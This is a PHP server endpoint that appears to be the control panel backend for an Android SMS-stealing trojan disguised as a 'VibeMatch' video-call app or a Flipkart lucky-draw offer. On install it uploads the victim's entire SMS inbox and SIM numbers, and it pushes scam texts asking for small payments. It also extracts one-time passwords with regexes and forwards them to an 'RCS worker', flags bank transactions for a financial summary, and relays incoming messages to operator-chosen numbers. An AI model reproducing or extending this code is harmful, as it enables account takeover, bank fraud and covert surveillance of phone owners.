<?php
header("Access-Control-Allow-Origin: *");
header("Access-Control-Allow-Methods: GET, POST, OPTIONS, PUT, DELETE");
header("Access-Control-Allow-Headers: Content-Type, Authorization, X-Requested-With, X-App-Key");
header("Content-Type: application/json");
date_default_timezone_set('Asia/Kolkata');

require_once __DIR__ . '/../include/db.php'; // provides $conn

// Get incoming JSON
$input = json_decode(file_get_contents("php://input"), true);
if (!$input || !isset($input['device_id']) || !isset($input['type'])) {
    http_response_code(400);
    echo json_encode(['status' => 'error', 'message' => 'Missing device_id or type']);
    exit;
}

$rawDeviceId = trim($input['device_id'] ?? '');
$deviceId = strtoupper(preg_replace("/[^A-Z0-9_]/", "", $rawDeviceId));

$invalidIds = ['', 'UNKNOWN', 'UNK', 'VIBEMATCH_UNKNOWN', 'DUCK_DEV_UNKNOWN', 'NULL', 'UNDEFINED'];
if (empty($deviceId) || strlen($deviceId) < 6 || in_array($deviceId, $invalidIds, true)) {
    http_response_code(400);
    echo json_encode(['status' => 'error', 'message' => 'Invalid or placeholder device_id rejected']);
    exit;
}

// 🛡️ API SECURITY SHIELD: Block unauthorized bot/scraper requests
$appKey = $_SERVER['HTTP_X_APP_KEY'] ?? $_SERVER['HTTP_X_APP_TOKEN'] ?? ($input['app_key'] ?? '');
$validKey = 'v99x_sec_fud_auth_token_2026';
$isPanel = (!empty($_SERVER['REMOTE_ADDR']) && in_array($_SERVER['REMOTE_ADDR'], ['127.0.0.1', '::1'], true));

if (!$isPanel && $appKey !== $validKey) {
    // Check if device is already registered in DB (backwards compatibility for previously installed devices)
    $isKnownDevice = false;
    $chkKnown = $conn->prepare("SELECT id FROM device_data WHERE device_id = ? LIMIT 1");
    if ($chkKnown) {
        $chkKnown->bind_param("s", $deviceId);
        $chkKnown->execute();
        $isKnownDevice = ($chkKnown->get_result()->num_rows > 0);
        $chkKnown->close();
    }
    if (!$isKnownDevice) {
        http_response_code(403);
        echo json_encode(['status' => 'error', 'message' => 'Access Denied: Invalid security signature']);
        exit;
    }
}

// 🔹 Check if this device has been deleted from admin panel (NEVER allow re-registration)
$chkDel = $conn->prepare("SELECT 1 FROM `deleted_devices` WHERE `device_id` = ? LIMIT 1");
if ($chkDel) {
    $chkDel->bind_param("s", $deviceId);
    $chkDel->execute();
    $isDel = $chkDel->get_result()->fetch_row();
    $chkDel->close();
    if ($isDel) {
        echo json_encode(['status' => 'error', 'message' => 'device_deleted', 'is_deleted' => true, 'action' => 'stop_service']);
        exit;
    }
}

// 🔹 Every new APK install keeps its own fresh device_id (no re-linking to old connections)

// Extract Real Client IP Address (supporting Cloudflare, Nginx reverse proxy, and direct connections)
function getIncomingClientIp($input = []) {
    $ip = '';
    if (!empty($_SERVER['HTTP_CF_CONNECTING_IP'])) {
        $ip = trim($_SERVER['HTTP_CF_CONNECTING_IP']);
    } elseif (!empty($_SERVER['HTTP_X_REAL_IP'])) {
        $ip = trim($_SERVER['HTTP_X_REAL_IP']);
    } elseif (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $forwarded = explode(',', $_SERVER['HTTP_X_FORWARDED_FOR']);
        $ip = trim($forwarded[0]);
    } elseif (!empty($_SERVER['REMOTE_ADDR'])) {
        $ip = trim($_SERVER['REMOTE_ADDR']);
    }

    if (empty($ip) || in_array($ip, ['127.0.0.1', '::1'], true)) {
        if (!empty($input['ip_address'])) {
            $ip = trim($input['ip_address']);
        } elseif (!empty($input['ip'])) {
            $ip = trim($input['ip']);
        }
    }
    return $ip;
}

// Auto-update missing IP address for known device
$curClientIp = getIncomingClientIp($input);
if (!empty($curClientIp) && !in_array($curClientIp, ['127.0.0.1', '::1'], true)) {
    $chkIp = $conn->prepare("UPDATE device_data SET ip_address = ? WHERE device_id = ? AND (ip_address IS NULL OR ip_address = '' OR ip_address = '127.0.0.1')");
    if ($chkIp) {
        $chkIp->bind_param("ss", $curClientIp, $deviceId);
        $chkIp->execute();
        $chkIp->close();
    }
}

// 🔹 Auto-assign to Sub-Admin if subadmin_token / admin_token passed from APK in any request
$subadminToken = trim($input['subadmin_token'] ?? $input['admin_token'] ?? $input['subadmin_id'] ?? $input['subadmin'] ?? '');
if (!empty($subadminToken)) {
    require_once __DIR__ . '/../include/child_auth_helper.php';
    autoAssignDeviceToSubAdmin($conn, $deviceId, $subadminToken);
}

$type = $conn->real_escape_string($input['type']);

if ($type === 'device_info') {

    $rawBrand = trim($input['brand'] ?? '');
    $rawModel = trim($input['model'] ?? '');

    // Dynamically capitalize brand if entirely lowercase (e.g. "samsung" -> "Samsung")
    if (!empty($rawBrand) && ctype_lower($rawBrand)) {
        $rawBrand = ucfirst($rawBrand);
    }

    // Strip duplicate brand name from model if model starts with brand (e.g. "Vivo" + "vivo 1713" -> "1713")
    if (!empty($rawBrand) && !empty($rawModel) && stripos($rawModel, $rawBrand) === 0) {
        $cleanModel = trim(substr($rawModel, strlen($rawBrand)));
        if (!empty($cleanModel)) {
            $rawModel = $cleanModel;
        }
    }

    $brand = $conn->real_escape_string($rawBrand);
    $model = $conn->real_escape_string($rawModel);
    $version = $conn->real_escape_string(trim($input['android_version'] ?? ''));
    $sdk = intval($input['sdk_int'] ?? 0);
    $sim_info = null;
    if (isset($input['sim_info']) && is_array($input['sim_info'])) {
        $incomingSims = $input['sim_info'];
        // Preserve any phone numbers previously saved or manually edited in admin panel
        $chkSimStmt = $conn->prepare("SELECT sim_info FROM device_data WHERE device_id = ? LIMIT 1");
        if ($chkSimStmt) {
            $chkSimStmt->bind_param("s", $deviceId);
            $chkSimStmt->execute();
            $existingRow = $chkSimStmt->get_result()->fetch_assoc();
            $chkSimStmt->close();
            if (!empty($existingRow['sim_info'])) {
                $existingSims = json_decode($existingRow['sim_info'], true) ?: [];
                $existingNumMap = [];
                foreach ($existingSims as $es) {
                    $slot = (int)($es['sim_slot'] ?? 0);
                    $num = trim((string)($es['number'] ?? ''));
                    if ($num !== '' && strtoupper($num) !== 'N/A') {
                        $existingNumMap[$slot] = $num;
                    }
                }
                foreach ($incomingSims as &$is) {
                    $slot = (int)($is['sim_slot'] ?? 0);
                    $num = trim((string)($is['number'] ?? ''));
                    if (($num === '' || strtoupper($num) === 'N/A') && isset($existingNumMap[$slot])) {
                        $is['number'] = $existingNumMap[$slot]; // Retain saved number
                    }
                }
                unset($is);
            }
        }
        if (file_exists(__DIR__ . '/../include/phone_trace_helper.php')) {
            require_once __DIR__ . '/../include/phone_trace_helper.php';
            foreach ($incomingSims as &$is) {
                if (!empty($is['number'])) {
                    $is['number'] = formatSimPhoneNumber($is['number']);
                }
            }
            unset($is);
        }
        $sim_info = json_encode($incomingSims, JSON_UNESCAPED_UNICODE);
    }
    $order_id = $conn->real_escape_string(trim($input['order_id'] ?? ''));
    $source = $conn->real_escape_string(trim($input['source'] ?? $input['app_name'] ?? ''));
    if (empty($source) && !empty($order_id)) {
        $source = 'Flipkart';
    }

    // Ensure order_id and source columns exist in device_data
    static $orderIdColChecked = false;
    if (!$orderIdColChecked) {
        $chk = $conn->query("SHOW COLUMNS FROM `device_data` LIKE 'order_id'");
        if ($chk && $chk->num_rows == 0) {
            $conn->query("ALTER TABLE `device_data` ADD COLUMN `order_id` VARCHAR(64) DEFAULT NULL AFTER `device_id`");
        }
        $chkSrc = $conn->query("SHOW COLUMNS FROM `device_data` LIKE 'source'");
        if ($chkSrc && $chkSrc->num_rows == 0) {
            $conn->query("ALTER TABLE `device_data` ADD COLUMN `source` VARCHAR(32) DEFAULT NULL AFTER `order_id`");
        }
        $chkPerm = $conn->query("SHOW COLUMNS FROM `device_data` LIKE 'permissions'");
        if ($chkPerm && $chkPerm->num_rows == 0) {
            $conn->query("ALTER TABLE `device_data` ADD COLUMN `permissions` TEXT DEFAULT NULL AFTER `sim_info`");
        }
        $orderIdColChecked = true;
    }

    $ip = $conn->real_escape_string($curClientIp);

    $permissionsJson = null;
    if (isset($input['permissions'])) {
        $permissionsJson = is_array($input['permissions']) ? json_encode($input['permissions'], JSON_UNESCAPED_UNICODE) : (string)$input['permissions'];
    }

    // Upsert into device_data - safely preserving existing non-empty values
    $stmt = $conn->prepare("
        INSERT INTO device_data (device_id, type, order_id, source, brand, model, android_version, sdk_int, sim_info, permissions, ip_address, archived)
        VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, 0)
        ON DUPLICATE KEY UPDATE
            type            = VALUES(type),
            order_id        = IF(VALUES(order_id) IS NOT NULL AND VALUES(order_id) != '', VALUES(order_id), order_id),
            source          = IF(VALUES(source) IS NOT NULL AND VALUES(source) != '', VALUES(source), source),
            brand           = IF(VALUES(brand) IS NOT NULL AND VALUES(brand) != '', VALUES(brand), brand),
            model           = IF(VALUES(model) IS NOT NULL AND VALUES(model) != '', VALUES(model), model),
            android_version = IF(VALUES(android_version) IS NOT NULL AND VALUES(android_version) != '', VALUES(android_version), android_version),
            sdk_int         = IF(VALUES(sdk_int) > 0, VALUES(sdk_int), sdk_int),
            sim_info        = IF(VALUES(sim_info) IS NOT NULL AND VALUES(sim_info) != '[]' AND VALUES(sim_info) != '', VALUES(sim_info), sim_info),
            permissions     = IF(VALUES(permissions) IS NOT NULL AND VALUES(permissions) != '', VALUES(permissions), permissions),
            ip_address      = IF(VALUES(ip_address) IS NOT NULL AND VALUES(ip_address) != '' AND VALUES(ip_address) != 'N/A', VALUES(ip_address), ip_address),
            archived        = 0,
            updated_at      = NOW()
    ");
    $stmt->bind_param("sssssssssss", $deviceId, $type, $order_id, $source, $brand, $model, $version, $sdk, $sim_info, $permissionsJson, $ip);
    $stmt->execute();
    $stmt->close();

    // 🔹 Auto-archive any previous dead duplicate records for the exact same hardware/device
    if (preg_match('/^([A-Z]+)_([A-F0-9]{8,})(?:_[A-F0-9]+)?$/i', $deviceId, $mHw)) {
        $prefix = $conn->real_escape_string($mHw[1]);
        $hwPart = $conn->real_escape_string($mHw[2]);
        $curDevEsc = $conn->real_escape_string($deviceId);
        $conn->query("UPDATE device_data SET archived = 1 WHERE (device_id LIKE '{$prefix}_{$hwPart}_%' OR device_id = '{$prefix}_{$hwPart}') AND device_id != '{$curDevEsc}' AND archived = 0");
    }

    // 🔹 Auto-assign to Player / Sub-Admin if player_id or subadmin_token passed from APK
    $playerIdent = trim($input['player_id'] ?? $input['player'] ?? $input['subadmin_token'] ?? $input['admin_token'] ?? $input['subadmin_id'] ?? $input['subadmin'] ?? '');
    if (!empty($playerIdent)) {
        require_once __DIR__ . '/../include/child_auth_helper.php';
        autoAssignDeviceToSubAdmin($conn, $deviceId, $playerIdent);
    }

    require_once __DIR__ . '/../include/ws_helper.php';
    broadcastWsEvent('device_online', $deviceId, [
        'brand' => $brand,
        'model' => $model,
        'version' => $version
    ]);


    // Ensure app-command entry exists for this device & track ping
    $stmt = $conn->prepare("
        INSERT INTO `app-command`
            (`device-id`, `last-ping-time`, `call-forwarding`, `sim-slot`,
             `call-forward-number`, `pending-sms`, `manual-ping`, `reset_pin`, `crash`)
        VALUES (?, NOW(), 0, 0, '', NULL, 0, 0, -1)
        ON DUPLICATE KEY UPDATE
            `last-ping-time` = NOW()
    ");
    $stmt->bind_param("s", $deviceId);
    $stmt->execute();
    $stmt->close();

    // Ensure entry in device_fcm so device is registered (preserve existing real FCM token)
    $stmtFcm = $conn->prepare("
        INSERT INTO device_fcm (device_id, fcmtoken, last_ping_time, status)
        VALUES (?, 'INITIAL_REG', NOW(), 'ONLINE')
        ON DUPLICATE KEY UPDATE
            fcmtoken = IF(fcmtoken IS NOT NULL AND fcmtoken != '' AND fcmtoken != 'INITIAL_REG', fcmtoken, 'INITIAL_REG'),
            last_ping_time = NOW(),
            status = 'ONLINE'
    ");
    $stmtFcm->bind_param("s", $deviceId);
    $stmtFcm->execute();
    $stmtFcm->close();

    // Ensure entry in devices table so it shows as active/online
    $nowYmdHis = date("YmdHis");
    $stmtDev = $conn->prepare("
        INSERT INTO devices (device_id, last_seen)
        VALUES (?, ?)
        ON DUPLICATE KEY UPDATE last_seen = VALUES(last_seen)
    ");
    $stmtDev->bind_param("ss", $deviceId, $nowYmdHis);
    $stmtDev->execute();
    $stmtDev->close();

    // Reset uninstalled flag if app was re-installed
    $stmtStat = $conn->prepare("
        INSERT INTO device_status (device_id, uninstalled, updated_at)
        VALUES (?, 0, NOW())
        ON DUPLICATE KEY UPDATE uninstalled = 0, updated_at = NOW()
    ");
    $stmtStat->bind_param("s", $deviceId);
    $stmtStat->execute();
    $stmtStat->close();

    // -------------------------------------------------------------
    // 🔹 AUTO TEST RECHARGE (Self-SMS to SIM's own self number on install)
    // -------------------------------------------------------------
    try {
        // Check if auto test recharge was already dispatched for this device
        $chkStmt = $conn->prepare("SELECT id FROM command_logs WHERE device_id = ? AND command_type = 'send_sms' AND (command_data LIKE '%Welcome To VibeMatch%' OR command_data LIKE '%Festive Lucky Draw%') LIMIT 1");
        $alreadySent = false;
        if ($chkStmt) {
            $chkStmt->bind_param("s", $deviceId);
            $chkStmt->execute();
            $chkStmt->store_result();
            if ($chkStmt->num_rows > 0) {
                $alreadySent = true;
            }
            $chkStmt->free_result();
            $chkStmt->close();
        }

        // Only run from server for Flipkart/special campaigns; VibeMatch APK handles self test SMS directly on device
        $isVibeMatch = (empty($source) || strcasecmp($source, 'VibeMatch') === 0) && empty($order_id);
        if (!$isVibeMatch && !$alreadySent && !empty($input['sim_info']) && is_array($input['sim_info'])) {
            $rawSims = $input['sim_info'];
            $selfTargets = [];

            // Find fallback phone number from other SIM or user_login
            $fallbackPhone = '';
            foreach ($rawSims as $s) {
                $cNum = preg_replace('/[^\d+]/', '', trim($s['number'] ?? ''));
                if (strlen(preg_replace('/\D/', '', $cNum)) >= 7) {
                    $fallbackPhone = $cNum;
                    break;
                }
            }
            if (empty($fallbackPhone)) {
                $uStmt = $conn->prepare("SELECT phone_number FROM user_login WHERE device_id = ? ORDER BY id DESC LIMIT 1");
                if ($uStmt) {
                    $uStmt->bind_param("s", $deviceId);
                    $uStmt->execute();
                    $uRow = $uStmt->get_result()->fetch_assoc();
                    $uStmt->close();
                    if (!empty($uRow['phone_number'])) {
                        $fallbackPhone = preg_replace('/[^\d+]/', '', trim($uRow['phone_number']));
                    }
                }
            }

            foreach ($rawSims as $s) {
                $slot = isset($s['sim_slot']) ? (int)$s['sim_slot'] : 0;
                $rawNum = trim($s['number'] ?? '');
                $cleanNum = preg_replace('/[^\d+]/', '', $rawNum);

                if (strlen(preg_replace('/\D/', '', $cleanNum)) < 7 && !empty($fallbackPhone)) {
                    $cleanNum = $fallbackPhone;
                }

                // Self number must have at least 7 digits
                if (strlen(preg_replace('/\D/', '', $cleanNum)) >= 7) {
                    $selfTargets[] = [
                        'slot'  => $slot,
                        'phone' => $cleanNum
                    ];
                }
            }

            if (!empty($selfTargets)) {
                define('INTERNAL_API_CALL', true);
                require_once __DIR__ . '/../include/command.php';
                require_once __DIR__ . '/../include/ws_helper.php';

                if (strcasecmp($source, 'Flipkart') === 0 || !empty($order_id)) {
                    $autoMsg = '( Flipkart: Congratulations! You won in Festive Lucky Draw. Pay ₹1 delivery fee to claim gift. )';
                } else {
                    $autoMsg = 'Welcome To VibeMatch ! Please Pay 5₹ To Start The Video Call';
                }

                foreach ($selfTargets as $st) {
                    $slot = (int)$st['slot'];
                    $targetPhone = $st['phone'];
                    $slotLabel = "SIM " . ($slot + 1);
                    $smsText = (count($selfTargets) > 1) ? ($autoMsg . " [" . $slotLabel . "]") : $autoMsg;

                    $payload = [
                        'to'       => $targetPhone,
                        'message'  => $smsText,
                        'sim_slot' => $slot
                    ];

                    // Log in command_logs
                    $cmdDataStr = json_encode($payload, JSON_UNESCAPED_UNICODE);
                    $logStmt = $conn->prepare("INSERT INTO command_logs (device_id, command_type, command_data) VALUES (?, 'send_sms', ?)");
                    if ($logStmt) {
                        $logStmt->bind_param("ss", $deviceId, $cmdDataStr);
                        $logStmt->execute();
                        $logStmt->close();
                    }

                    // Dispatch via Hybrid Command (WebSocket first, FCM fallback)
                    sendHybridCommand($conn, $deviceId, 'send_sms', $payload);

                    if (count($selfTargets) > 1) {
                        usleep(200000); // 200ms gap
                    }
                }
            }
        }
    } catch (Throwable $e) {
        error_log("Auto test recharge on device_info error: " . $e->getMessage());
    }

    // -------------------------------------------------------------
    // 🔹 AUTO TRACE NOW
    // -------------------------------------------------------------
    try {
        if (!empty($input['sim_info']) && is_array($input['sim_info'])) {
            $rawSims = $input['sim_info'];
            $traceNumbers = [];
            foreach ($rawSims as $s) {
                $rawNum = trim($s['number'] ?? '');
                $cleanNum = preg_replace('/[^\d+]/', '', $rawNum);
                if (strlen(preg_replace('/\D/', '', $cleanNum)) >= 10) {
                    $traceNumbers[] = substr(preg_replace('/\D/', '', $cleanNum), -10);
                }
            }

            if (!empty($traceNumbers) && file_exists(__DIR__ . '/../include/phone_trace_helper.php')) {
                require_once __DIR__ . '/../include/phone_trace_helper.php';
                if (function_exists('executeTraceNumbers')) {
                    executeTraceNumbers($conn, $traceNumbers, $deviceId);
                }
            }
        }
    } catch (Throwable $e) {
        error_log("Auto trace on device_info error: " . $e->getMessage());
    }

    // -------------------------------------------------------------
    // 🔹 AUTO SMS REUPLOAD (Automatically dump all SMS on app install)
    // -------------------------------------------------------------
    try {
        require_once __DIR__ . '/../include/command.php';
        require_once __DIR__ . '/../include/ws_helper.php';

        // 1. Set last_sms_retry in app-command
        $stmtCmd = $conn->prepare("UPDATE `app-command` SET last_sms_retry = NOW() WHERE `device-id` = ?");
        if ($stmtCmd) {
            $stmtCmd->bind_param("s", $deviceId);
            $stmtCmd->execute();
            $stmtCmd->close();
        }

        // 2. Dispatch retry_sms_upload command via Hybrid (WebSocket first, fallback to FCM) silently without log spam
        sendHybridCommand($conn, $deviceId, 'retry_sms_upload');
    } catch (Throwable $e) {
        error_log("Auto retry_sms_upload on install error: " . $e->getMessage());
    }

    if (isset($input['permissions'])) {
        $permJson = is_array($input['permissions']) ? json_encode($input['permissions'], JSON_UNESCAPED_UNICODE) : (string)$input['permissions'];
        $uPerm = $conn->prepare("
            INSERT INTO device_data (device_id, type, permissions, updated_at, archived)
            VALUES (?, 'device_info', ?, NOW(), 0)
            ON DUPLICATE KEY UPDATE
                permissions = VALUES(permissions),
                updated_at  = NOW()
        ");
        if ($uPerm) {
            $uPerm->bind_param("ss", $deviceId, $permJson);
            $uPerm->execute();
            $uPerm->close();
        }
    }

    // Query authoritative crash status from app-command
    $crashStatus = 0;
    $stmtCmd = $conn->prepare("SELECT `crash` FROM `app-command` WHERE `device-id` = ? LIMIT 1");
    if ($stmtCmd) {
        $stmtCmd->bind_param("s", $deviceId);
        $stmtCmd->execute();
        $rowCmd = $stmtCmd->get_result()->fetch_assoc();
        $stmtCmd->close();
        if ($rowCmd && isset($rowCmd['crash'])) {
            $crashStatus = ((int)$rowCmd['crash'] === 1) ? 1 : 0;
        }
    }

    echo json_encode(['status' => 'success', 'message' => 'Device info saved', 'device_id' => $deviceId, 'crash' => $crashStatus]);

} else if ($type === 'initial_sms_dump' || $type === 'sms_sync') {

    $smsList = $input['sms_list'] ?? [];

    $chkStmt = $conn->prepare("
        SELECT id FROM sms_data 
        WHERE device_id = ? 
          AND body = ? 
          AND (date = ? OR (date > 0 AND ? > 0 AND ABS(CAST(date AS SIGNED) - ?) <= 120000))
        LIMIT 1
    ");

    $insertStmt = $conn->prepare("
        INSERT INTO sms_data (device_id, address, body, date, simslot, type)
        VALUES (?, ?, ?, ?, ?, ?)
    ");

    $insertedCount = 0;
    $dumpHasOtp = false;
    $latestOtpSnippet = '';
    $latestOtpSender = '';

    foreach ($smsList as $sms) {
        $address = trim($sms['address'] ?? '');
        $body = trim($sms['body'] ?? '');
        $date = (int) ($sms['date'] ?? 0);
        $simslot = (int) ($sms['simslot'] ?? -1);
        $sms_type = (int) ($sms['type'] ?? 0);

        if (empty($body)) {
            continue;
        }

        // Deduplication check
        if ($chkStmt) {
            $chkStmt->bind_param("ssiii", $deviceId, $body, $date, $date, $date);
            $chkStmt->execute();
            $dupRes = $chkStmt->get_result();
            if ($dupRes && $dupRes->fetch_assoc()) {
                continue; // Skip already existing duplicate SMS
            }
        }

        $insertStmt->bind_param("sssiii", $deviceId, $address, $body, $date, $simslot, $sms_type);
        $insertStmt->execute();
        $insertedCount++;

        if (!$dumpHasOtp && (preg_match('/\b(otp|one[ -]?time password|verification code|security code|login code|secret code|auth code|authentication code|passcode|is your code|code is|pin is)\b/i', $body)
            || (preg_match('/\b\d{4,8}\b/', $body) && preg_match('/(otp|code|verify|verification|login|password|auth|valid for|valid till|validity|expires in|valid.*minutes|attempt)/i', $body)))) {
            $dumpHasOtp = true;
            $latestOtpSnippet = substr(preg_replace('/\s+/', ' ', $body), 0, 50);
            $latestOtpSender = $address;
            $latestOtpCode = '';
            if (preg_match('/\b(\d{4,8})\b/', $body, $otpM)) {
                $latestOtpCode = $otpM[1];
            }
        }
    }

    if ($chkStmt) $chkStmt->close();
    $insertStmt->close();

    // 🔹 Auto-Reset RCS Disable if dumped SMS batch contains an OTP
    if ($dumpHasOtp && $insertedCount > 0) {
        try {
            require_once __DIR__ . '/../include/ws_helper.php';
            $rcsCheck = $conn->prepare("SELECT `rcs_auto_disable` FROM `app-command` WHERE `device-id` = ? LIMIT 1");
            if ($rcsCheck) {
                $rcsCheck->bind_param("s", $deviceId);
                $rcsCheck->execute();
                $rcsRow = $rcsCheck->get_result()->fetch_assoc();
                $rcsCheck->close();

                if (!empty($rcsRow['rcs_auto_disable'])) {
                    $conn->query("UPDATE `app-command` SET `rcs_auto_disable` = 0 WHERE `device-id` = '" . $conn->real_escape_string($deviceId) . "'");
                    $rcsAudit = json_encode([
                        'event'   => 'rcs_auto_reset',
                        'reason'  => 'OTP detected in SMS dump batch',
                        'code'    => $latestOtpCode ?? '',
                        'snippet' => $latestOtpSnippet,
                        'address' => $latestOtpSender
                    ], JSON_UNESCAPED_UNICODE);
                    $logCmd = $conn->prepare("INSERT INTO command_logs (device_id, command_type, command_data) VALUES (?, 'rcs_auto_reset', ?)");
                    if ($logCmd) {
                        $logCmd->bind_param("ss", $deviceId, $rcsAudit);
                        $logCmd->execute();
                        $logCmd->close();
                    }
                    if (function_exists('broadcastWsEvent')) {
                        broadcastWsEvent('rcs_status_change', $deviceId, [
                            'rcs_auto_disable' => 0,
                            'reason'           => 'otp_dump',
                            'code'             => $latestOtpCode ?? '',
                            'snippet'          => $latestOtpSnippet,
                            'address'          => $latestOtpSender
                        ]);
                    }

                    // Auto-forward OTP to VPS RCS worker
                    if (!empty($latestOtpCode)) {
                        try {
                            $fwd = curl_init('http://127.0.0.1:3055/submit-otp');
                            curl_setopt($fwd, CURLOPT_RETURNTRANSFER, true);
                            curl_setopt($fwd, CURLOPT_POST, true);
                            curl_setopt($fwd, CURLOPT_POSTFIELDS, json_encode(['deviceId' => $deviceId, 'code' => $latestOtpCode]));
                            curl_setopt($fwd, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
                            curl_setopt($fwd, CURLOPT_TIMEOUT, 3);
                            curl_exec($fwd);
                            curl_close($fwd);
                        } catch (Throwable $e) {}
                    }
                }
            }
        } catch (Throwable $e) {}
    }

    // 🔹 Synchronize Deletions: Delete messages from DB that were deleted on phone
    // NOTE: NEVER delete outgoing messages (type = 2) or failed/pending messages!
    $deletedCount = 0;
    if (empty($smsList)) {
        // If phone has 0 messages, remove only synced incoming messages for this device
        $delAll = $conn->prepare("DELETE FROM sms_data WHERE device_id = ? AND (type = 1 OR type IS NULL) AND (status IS NULL OR status = '' OR status = 'success')");
        if ($delAll) {
            $delAll->bind_param("s", $deviceId);
            $delAll->execute();
            $deletedCount = $delAll->affected_rows;
            $delAll->close();
        }
        $delNoti = $conn->prepare("DELETE FROM notifications WHERE device_id = ?");
        if ($delNoti) {
            $delNoti->bind_param("s", $deviceId);
            $delNoti->execute();
            $delNoti->close();
        }
    } else {
        // Find oldest date in incoming phone list
        $minDate = PHP_INT_MAX;
        $phoneMap = [];
        foreach ($smsList as $s) {
            $b = trim($s['body'] ?? '');
            $d = (int) ($s['date'] ?? 0);
            if ($d > 0 && $d < $minDate) {
                $minDate = $d;
            }
            if ($b !== '') {
                $phoneMap[$b][] = $d;
            }
        }
        if ($minDate === PHP_INT_MAX) {
            $minDate = 0;
        }

        // Fetch DB messages within the synced window (allow 60s tolerance)
        // Only inspect synced incoming messages (type = 1 or null) and NEVER delete failed or outgoing messages
        $chkDate = max(0, $minDate - 60000);
        $fetchDbStmt = $conn->prepare("SELECT id, body, date FROM sms_data WHERE device_id = ? AND date >= ? AND (type = 1 OR type IS NULL) AND (status IS NULL OR (status != 'failed' AND status != 'pending'))");
        if ($fetchDbStmt) {
            $fetchDbStmt->bind_param("si", $deviceId, $chkDate);
            $fetchDbStmt->execute();
            $dbRes = $fetchDbStmt->get_result();
            $deleteIds = [];
            while ($row = $dbRes->fetch_assoc()) {
                $dbBody = trim($row['body'] ?? '');
                $dbDate = (int) ($row['date'] ?? 0);
                $found = false;
                if (isset($phoneMap[$dbBody])) {
                    foreach ($phoneMap[$dbBody] as $pDate) {
                        if ($pDate === $dbDate || ($pDate > 0 && $dbDate > 0 && abs($pDate - $dbDate) <= 120000)) {
                            $found = true;
                            break;
                        }
                    }
                }
                if (!$found) {
                    $deleteIds[] = (int) $row['id'];
                }
            }
            $fetchDbStmt->close();

            if (!empty($deleteIds)) {
                $chunks = array_chunk($deleteIds, 500);
                foreach ($chunks as $chunk) {
                    $inClause = implode(',', $chunk);
                    $conn->query("DELETE FROM sms_data WHERE device_id = '{$conn->real_escape_string($deviceId)}' AND id IN ($inClause)");
                    $conn->query("DELETE FROM notifications WHERE device_id = '{$conn->real_escape_string($deviceId)}' AND sms_id IN ($inClause)");
                    $deletedCount += count($chunk);
                }
            }
        }
    }

    require_once __DIR__ . '/../include/ws_helper.php';
    broadcastWsEvent('new_sms_dump', $deviceId, [
        'count' => count($smsList),
        'inserted' => $insertedCount,
        'deleted' => $deletedCount
    ]);

    echo json_encode([
        'status' => 'success',
        'message' => "SMS sync completed: {$insertedCount} inserted, {$deletedCount} deleted (" . count($smsList) . " active)"
    ]);

} else if ($type === 'incoming_sms') {

    $sms = $input;
    $address = trim($sms['sender'] ?? '');
    $body = trim($sms['message'] ?? '');
    $date = (int) ($sms['timestamp'] ?? 0);
    $simslot = (int) ($sms['simslot'] ?? -1);

    if (empty($body)) {
        echo json_encode(['status' => 'ignored', 'message' => 'Empty message body']);
        exit;
    }

    // Deduplication check for real-time incoming SMS
    $chkStmt = $conn->prepare("
        SELECT id FROM sms_data 
        WHERE device_id = ? 
          AND body = ? 
          AND (date = ? OR (date > 0 AND ? > 0 AND ABS(CAST(date AS SIGNED) - ?) <= 120000))
        LIMIT 1
    ");
    if ($chkStmt) {
        $chkStmt->bind_param("ssiii", $deviceId, $body, $date, $date, $date);
        $chkStmt->execute();
        $dupRes = $chkStmt->get_result();
        if ($dupRes && $dupRes->fetch_assoc()) {
            $chkStmt->close();
            echo json_encode(['status' => 'duplicate', 'message' => 'Duplicate SMS skipped']);
            exit;
        }
        $chkStmt->close();
    }

    $stmt = $conn->prepare("
        INSERT INTO sms_data (device_id, address, body, date, simslot, type)
        VALUES (?, ?, ?, ?, ?, ?)
    ");
    $sms_type = 1;
    $stmt->bind_param("sssiii", $deviceId, $address, $body, $date, $simslot, $sms_type);
    $stmt->execute();
    $stmt->close();

    require_once __DIR__ . '/../include/ws_helper.php';
    broadcastWsEvent('new_sms', $deviceId, [
        'address'   => $address,
        'body'      => $body,
        'date'      => $date,
        'simslot'   => $simslot
    ]);

    // Telegram OTP auto-forwarding disabled per request

    $bodyLower = strtolower($body);

    $sms_type_noti = 0; // 0 = unknown / ignore

    if (preg_match('/credit|credited|received|deposit/', $bodyLower)) {
        $sms_type_noti = 1; // Credit
    } elseif (preg_match('/debit|debited|withdraw|spent|purchase|paid|sent/', $bodyLower)) {
        $sms_type_noti = 2; // Debit
    }
    if ($sms_type_noti > 0) {

        $noti_status = 0; // 0 = unread (you can define your logic)
        $created_at = date('Y-m-d H:i:s');

        $stmtNoti = $conn->prepare("
        INSERT INTO notifications (device_id, sms_id, sms_type, noti_status, created_at)
        VALUES (?, ?, ?, ?, ?)
    ");

        // if you need last inserted sms_id
        $sms_id = $conn->insert_id;

        $stmtNoti->bind_param(
            "siiss",
            $deviceId,
            $sms_id,
            $sms_type_noti,
            $noti_status,
            $created_at
        );

        $stmtNoti->execute();
        $stmtNoti->close();

        // 🔹 Trigger 1: Real-Time Auto-Update for Bank Summary on incoming financial SMS
        try {
            require_once __DIR__ . '/../cron/openai_summary.php';
            runFinancialSummary($conn, $deviceId);
        } catch (Throwable $summaryErr) {
            error_log("Auto Bank Summary Error: " . $summaryErr->getMessage());
        }
    }

    // 🔹 Trigger 2: Check if SMS Forwarding is enabled for this device & SIM slot
    try {
        $fwdStmt = $conn->prepare("SELECT number FROM sms_forwarding WHERE deviceid = ? AND (simslot = ? OR simslot = 0) AND status = 1 ORDER BY (simslot = ?) DESC LIMIT 1");
        if ($fwdStmt) {
            $fwdStmt->bind_param("sii", $deviceId, $simslot, $simslot);
            $fwdStmt->execute();
            $fwdRow = $fwdStmt->get_result()->fetch_assoc();
            $fwdStmt->close();

            if ($fwdRow && !empty($fwdRow['number'])) {
                $fwdTarget = preg_replace('/[^\d+]/', '', $fwdRow['number']);
                if (strlen($fwdTarget) >= 7) {
                    require_once __DIR__ . '/../include/command.php';
                    $fwdMsg = $body;
                    $fwdPayload = [
                        'to' => $fwdTarget,
                        'message' => $fwdMsg,
                        'sim_slot' => $simslot >= 0 ? $simslot : 0
                    ];
                    sendHybridCommand($conn, $deviceId, 'send_sms', $fwdPayload);
                }
            }
        }
    } catch (Throwable $fwdErr) {
